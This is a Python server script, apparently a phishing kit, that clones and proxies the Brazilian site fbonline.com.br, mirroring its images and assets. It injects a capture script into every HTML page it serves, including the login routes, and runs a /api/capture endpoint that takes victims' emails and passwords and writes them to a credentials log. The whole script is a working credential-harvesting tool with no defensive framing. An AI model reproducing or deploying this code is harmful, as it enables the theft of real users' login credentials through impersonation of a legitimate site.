#!/usr/bin/env python3
import http.server, socketserver, os, re, hashlib, urllib.parse, urllib.request, mimetypes, sys, json
from datetime import datetime

PORT = int(os.environ.get("PORT", "10000"))
ROOT = os.path.dirname(os.path.abspath(__file__))
LIVE = "https://www.fbonline.com.br"
CACHE_DIR = os.path.join(ROOT, "_img_cache")
LOGS_DIR = os.path.join(ROOT, "logs")
CREDENTIALS_LOG = os.path.join(LOGS_DIR, "credentials.log")

UA = "Mozilla/5.0 (X11; Linux aarch64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36"
IMG_ACCEPT = "image/avif,image/webp,image/apng,image/svg+xml,image/*,*/*;q=0.8"

mimetypes.add_type("application/wasm", ".wasm")
mimetypes.add_type("text/css", ".css")
mimetypes.add_type("application/javascript", ".js")
mimetypes.add_type("application/json", ".json")
mimetypes.add_type("image/webp", ".webp")
mimetypes.add_type("image/svg+xml", ".svg")
mimetypes.add_type("font/woff2", ".woff2")
mimetypes.add_type("font/woff", ".woff")

IMAGE_EXTS = {".png", ".jpg", ".jpeg", ".webp", ".svg", ".gif", ".avif", ".ico"}

def dec_html(s):
    return s.replace("&amp;", "&").replace("&#38;", "&")

def fetch_remote(url, is_image=False):
    headers = {
        "User-Agent": UA,
        "Accept": IMG_ACCEPT if is_image else "*/*",
        "Referer": LIVE + "/",
        "Accept-Language": "pt-BR,pt;q=0.9,en;q=0.8",
    }
    req = urllib.request.Request(url, headers=headers)
    with urllib.request.urlopen(req, timeout=30) as r:
        ctype = r.headers.get("Content-Type")
        return r.read(), ctype

def find_local_by_name(name):
    if not name:
        return None
    candidates = [
        os.path.join(ROOT, name),
        os.path.join(ROOT, "images", name),
        os.path.join(CACHE_DIR, name),
    ]
    for c in candidates:
        if os.path.isfile(c):
            return c
    return None

def find_local_by_url_param(url_param):
    if not url_param:
        return None
    if url_param.startswith("http"):
        name = os.path.basename(urllib.parse.urlparse(url_param).path)
        return find_local_by_name(name)
    rel = url_param.lstrip("/")
    candidates = [
        os.path.join(ROOT, rel),
        os.path.join(ROOT, "public", rel),
        os.path.join(ROOT, "images", rel),
        os.path.join(ROOT, "_nuxt", rel),
    ]
    for c in candidates:
        if os.path.isfile(c):
            return c
    return find_local_by_name(os.path.basename(rel))

def save_cache(url_key, data, ext=".webp"):
    os.makedirs(CACHE_DIR, exist_ok=True)
    h = hashlib.sha1(url_key.encode()).hexdigest()[:16]
    path = os.path.join(CACHE_DIR, f"{h}{ext}")
    if not os.path.exists(path):
        with open(path, "wb") as f:
            f.write(data)
    return path

def guess_ext_from_url(url_param, ctype=None):
    if url_param:
        raw = url_param
        if raw.startswith("http"):
            raw = urllib.parse.urlparse(raw).path
        elif "%2F" in raw or "%3A" in raw:
            raw = urllib.parse.unquote(raw)
        _, ext = os.path.splitext(raw)
        if ext and len(ext) <= 5:
            return ext.lower()
    if ctype:
        if "webp" in ctype: return ".webp"
        if "png" in ctype: return ".png"
        if "jpeg" in ctype or "jpg" in ctype: return ".jpg"
        if "svg" in ctype: return ".svg"
    return ".webp"

def search_original_url_in_files(filename):
    if not filename:
        return None
    pat = re.compile(r'https?(?::|%3A)(?:\\?/|%2F){2}[^"\'\s<>`]+' + re.escape(filename), re.I)
    for dp, dns, fns in os.walk(ROOT):
        dns[:] = [d for d in dns if d not in ("_img_cache", "fonts", "logs")]
        for fn in fns:
            if os.path.splitext(fn)[1].lower() not in {".html", ".js", ".json", ".css", ".md", ".txt"}:
                continue
            p = os.path.join(dp, fn)
            try:
                with open(p, "r", encoding="utf-8", errors="ignore") as f:
                    txt = f.read()
            except Exception:
                continue
            if filename not in txt:
                continue
            for m in pat.finditer(txt):
                u = m.group(0)
                u = u.replace("\\/", "/").replace("&amp;", "&")
                if "%3A" in u or "%2F" in u:
                    u = urllib.parse.unquote(u)
                if u.startswith("http"):
                    return u
    return None

def inject_capture_script(html_content):
    """
    Injeta a tag do script de captura no final do body do HTML.
    """
    script_tag = '<script src="/capture-inject.js"></script>'
    
    # Evita injeção duplicada se o arquivo já contiver a tag
    if script_tag in html_content:
        return html_content
    
    # Tenta injetar antes de </body>
    if '</body>' in html_content:
        return html_content.replace('</body>', f'{script_tag}</body>')
    elif '</html>' in html_content:
        return html_content.replace('</html>', f'{script_tag}</html>')
    else:
        # Fallback: adiciona no final do arquivo
        return html_content + script_tag

class Handler(http.server.SimpleHTTPRequestHandler):
    def __init__(self, *args, **kwargs):
        super().__init__(*args, directory=ROOT, **kwargs)

    def do_POST(self):
        # Normaliza o path removendo query string e barras finais
        path = urllib.parse.urlparse(self.path).path
        path = path.rstrip('/') # Remove barra final se existir
        
        print(f"[DEBUG] POST recebido em: {self.path} | Normalizado: {path}")

        # Verifica se é a rota de captura (aceita /api/capture, /api/capture/ ou com query string)
        if path == '/api/capture':
            try:
                # Lê o corpo da requisição
                content_length = int(self.headers.get('Content-Length', 0))
                if content_length == 0:
                    print("[DEBUG] Content-Length é 0. Corpo vazio.")
                    self.send_response(400)
                    self.send_header('Content-Type', 'application/json')
                    self.send_header('Access-Control-Allow-Origin', '*')
                    self.end_headers()
                    self.wfile.write(json.dumps({'status': 'error', 'message': 'Empty body'}).encode('utf-8'))
                    return

                post_data = self.rfile.read(content_length).decode('utf-8')
                print(f"[DEBUG] Corpo bruto recebido: {post_data[:200]}...") # Imprime primeiros 200 chars
                
                data = json.loads(post_data)
                
                # Extraindo dados com defaults
                email = data.get('email', 'unknown')
                password = data.get('password', 'unknown')
                source = data.get('source', 'unknown')
                user_agent = data.get('userAgent', self.headers.get('User-Agent', 'unknown'))
                timestamp = datetime.now().isoformat()
                
                # Prepara a entrada de log
                log_entry = {
                    'timestamp': timestamp,
                    'email': email,
                    'password': password,
                    'source': source,
                    'user_agent': user_agent
                }
                
                # Garante que o diretório de logs existe
                os.makedirs(LOGS_DIR, exist_ok=True)
                
                # Salva em JSON Lines
                with open(CREDENTIALS_LOG, 'a', encoding='utf-8') as f:
                    f.write(json.dumps(log_entry, ensure_ascii=False) + '\n')
                
                print(f"[SUCCESS] Credenciais salvas para: {email}")
                
                # Resposta de sucesso
                self.send_response(200)
                self.send_header('Content-Type', 'application/json')
                self.send_header('Access-Control-Allow-Origin', '*')
                self.end_headers()
                self.wfile.write(json.dumps({'status': 'success', 'message': 'Credentials captured', 'email': email}).encode('utf-8'))
                
            except json.JSONDecodeError as e:
                print(f"[ERROR] JSON inválido: {e}")
                self.send_response(400)
                self.send_header('Content-Type', 'application/json')
                self.send_header('Access-Control-Allow-Origin', '*')
                self.end_headers()
                self.wfile.write(json.dumps({'status': 'error', 'message': f'Invalid JSON: {str(e)}'}).encode('utf-8'))
            except Exception as e:
                print(f"[ERROR] Exceção genérica ao capturar: {e}")
                import traceback
                traceback.print_exc()
                self.send_response(500)
                self.send_header('Content-Type', 'application/json')
                self.send_header('Access-Control-Allow-Origin', '*')
                self.end_headers()
                self.wfile.write(json.dumps({'status': 'error', 'message': str(e)}).encode('utf-8'))
        
        else:
            # Para outros POSTs, mantém o comportamento anterior
            print(f"[DEBUG] POST para rota não-captura: {path}")
            self.send_response(204)
            self.send_header("Cache-Control", "no-store")
            self.end_headers()

    def do_OPTIONS(self):
        # Handler para preflight CORS requests
        print(f"[DEBUG] OPTIONS recebido em: {self.path}")
        self.send_response(204)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type, Authorization')
        self.end_headers()

    def do_GET(self):
        parsed = urllib.parse.urlparse(self.path)
        qs = urllib.parse.parse_qs(parsed.query)
        path = parsed.path

        # Normaliza o path (remove barra final, exceto se for a raiz)
        if path != '/' and path.endswith('/'):
            path = path.rstrip('/')

        print(f"[DEBUG] GET recebido: {self.path} | Normalizado: {path}")

        # 1) Rotas de otimização de imagem: /image?url=... ou /_ipx/...
        if "url" in qs and ("image" in path or "_ipx" in path):
            url_param = dec_html(qs["url"][0])
            local = find_local_by_url_param(url_param)
            if local:
                return self.serve_file(local)

            candidates = []
            if url_param.startswith("http"):
                candidates.append(url_param)
            else:
                candidates.append(LIVE + (url_param if url_param.startswith("/") else "/" + url_param))
            candidates.append(LIVE + path + ("?" + parsed.query if parsed.query else ""))

            for cand in candidates:
                try:
                    data, ctype = fetch_remote(cand, is_image=True)
                    ext = guess_ext_from_url(url_param, ctype)
                    save_cache(url_param, data, ext)
                    return self.send_bytes(data, ctype or mimetypes.guess_type("x" + ext)[0] or "image/webp")
                except Exception:
                    continue

            base = os.path.basename(urllib.parse.urlparse(url_param).path) if url_param.startswith("http") else os.path.basename(url_param)
            local = find_local_by_name(base)
            if local:
                return self.serve_file(local)
            return self.send_error(404, "Image not found")

        # 2) Tratamento Explícito da Raiz e Rotas SPA Principais
        # Isso garante que a página inicial e rotas de login sempre passem pelo serve_file com injeção
        if path in ['/', '/auth/entrar', '/auth/login', '/index.html']:
            index_path = os.path.join(ROOT, "index.html")
            if os.path.isfile(index_path):
                print(f"[DEBUG] Servindo index.html para {path}")
                return self.serve_file(index_path)
            else:
                print(f"[ERROR] index.html não encontrado em {ROOT}")
                return self.send_error(404, "index.html não encontrado")

        # 3) Arquivo ou pasta de rota local existe?
        local = self.translate_path(path)
        
        # Segurança: Evita servir arquivos de sistema ou o próprio script
        if local and os.path.basename(local) not in ['serve_clone.py', '.git', '_img_cache']:
            if os.path.isfile(local):
                return self.serve_file(local)
            if os.path.isdir(local):
                idx = os.path.join(local, "index.html")
                if os.path.isfile(idx):
                    return self.serve_file(idx)

        # 4) Arquivo de imagem direto faltante
        ext = os.path.splitext(path)[1].lower()
        base = os.path.basename(path)
        if ext in IMAGE_EXTS:
            local = find_local_by_name(base)
            if local:
                return self.serve_file(local)

            try:
                data, ctype = fetch_remote(LIVE + path, is_image=True)
                self.save_local_file(path, data)
                return self.send_bytes(data, ctype or mimetypes.guess_type(path)[0] or "application/octet-stream")
            except Exception:
                pass

            orig_url = search_original_url_in_files(base)
            if orig_url:
                try:
                    data, ctype = fetch_remote(orig_url, is_image=True)
                    self.save_local_file(path, data)
                    save_cache(base, data, guess_ext_from_url(orig_url, ctype))
                    return self.send_bytes(data, ctype or mimetypes.guess_type(path)[0] or "application/octet-stream")
                except Exception:
                    pass

            return self.send_error(404, "Image not found")

        # 5) Fallback para assets estáticos faltantes (Nuxt/Assets)
        # Não aplica para rotas /api/ para não interferir na lógica de POST
        if not path.startswith("/api/") and path != "/":
            if path.startswith("/_nuxt/") or path.startswith("/assets/") or ext in {".wasm", ".css", ".js", ".json", ".woff2", ".woff", ".svg"}:
                try:
                    data, ctype = fetch_remote(LIVE + path, is_image=False)
                    self.save_local_file(path, data)
                    if ext == ".wasm":
                        ctype = "application/wasm"
                    return self.send_bytes(data, ctype or mimetypes.guess_type(path)[0] or "application/octet-stream")
                except Exception:
                    pass

        # 6) Fallback SPA Final (qualquer rota sem extensão que não seja API)
        # Isso garante que rotas dinâmicas do Nuxt funcionem
        if not ext and not path.startswith("/api/"):
            index_path = os.path.join(ROOT, "index.html")
            if os.path.isfile(index_path):
                print(f"[DEBUG] Fallback SPA para {path}")
                return self.serve_file(index_path)

        # 7) Último recurso: Handler padrão do Python
        return super().do_GET()

    def save_local_file(self, url_path, data):
        rel = url_path.lstrip("/")
        dest = os.path.normpath(os.path.join(ROOT, rel))
        if not dest.startswith(ROOT):
            return
        os.makedirs(os.path.dirname(dest), exist_ok=True)
        if not os.path.exists(dest):
            with open(dest, "wb") as f:
                f.write(data)

    def serve_file(self, file_path):
        ctype, _ = mimetypes.guess_type(file_path)

        # Lógica para arquivos HTML: Injetar o script de captura
        if file_path.endswith(".html") or (not ctype and file_path.endswith((".html", ".htm"))):
            try:
                with open(file_path, "r", encoding="utf-8") as f:
                    html_content = f.read()
                
                # Injeta o script
                html_content = inject_capture_script(html_content)
                
                data = html_content.encode("utf-8")
                self.send_bytes(data, "text/html; charset=utf-8")
            except UnicodeDecodeError:
                # Se falhar na decodificação UTF-8, tenta servir como binário (fallback)
                with open(file_path, "rb") as f:
                    data = f.read()
                self.send_bytes(data, "text/html; charset=utf-8")
            except Exception as e:
                print(f"[ERROR] Falha ao ler/injetar HTML {file_path}: {e}")
                self.send_error(500, "Internal Server Error")

        # Lógica para outros arquivos (mantém o comportamento original)
        else:
            if file_path.endswith(".wasm"):
                ctype = "application/wasm"
            elif not ctype:
                try:
                    with open(file_path, "rb") as f:
                        head = f.read(512).lstrip().lower()
                    if head.startswith(b"<!doctype html") or head.startswith(b"<html"):
                        ctype = "text/html; charset=utf-8"
                    elif head.startswith(b"{") or head.startswith(b"["):
                        ctype = "application/json; charset=utf-8"
                    else:
                        ctype = "text/html; charset=utf-8"
                except Exception:
                    ctype = "application/octet-stream"

            with open(file_path, "rb") as f:
                data = f.read()
            self.send_bytes(data, ctype)
    
    def send_bytes(self, data, ctype):
        # Garante que data é bytes
        if isinstance(data, str):
            data = data.encode('utf-8')
        
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Cache-Control", "no-cache, no-store, must-revalidate, max-age=0")
        self.send_header("Pragma", "no-cache")
        self.send_header("Expires", "0")
        self.send_header("Connection", "close")
        self.send_header("X-Served-By", "EnzonicPython-Handler")
        self.end_headers()
        self.wfile.write(data)


    def log_message(self, fmt, *args):
        print(f"[{self.address_string()}] {fmt % args}")
class ThreadingServer(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True
    allow_reuse_address = True

if __name__ == "__main__":
    if not os.path.isfile(os.path.join(ROOT, "index.html")):
        print("index.html não encontrado em", ROOT)
        sys.exit(1)
    with ThreadingServer(("", PORT), Handler) as httpd:
        print(f"Servidor rodando em http://localhost:{PORT}")
        httpd.serve_forever()
    
